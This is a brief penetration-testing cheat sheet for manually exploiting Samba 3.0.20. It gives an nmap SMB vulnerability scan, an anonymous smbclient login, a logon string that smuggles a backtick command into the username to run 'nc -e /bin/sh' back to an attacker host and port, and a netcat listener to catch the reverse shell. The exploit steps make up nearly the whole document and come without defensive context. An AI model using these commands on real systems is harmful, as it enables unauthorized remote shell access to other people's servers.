### SAMBA

**//////////////////////////////////SAMBA 3.0.20 Manual Exploit////////////////////////////////////////**

`nmap -T4 -sS -sC -Pn -A --script smb-vuln* ip`

**Log in anonymous:**

**Connect to client without user name or password:**

`smbclient //ip/tmp`

**Spin shell after logging in anonymous**

logon "./=`nohup nc -e /bin/sh ATTACKER-IP ATTACKER-PORT"

**from attacker listen on port coming form samba:**

`nc -nlvp 4444`


/////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////
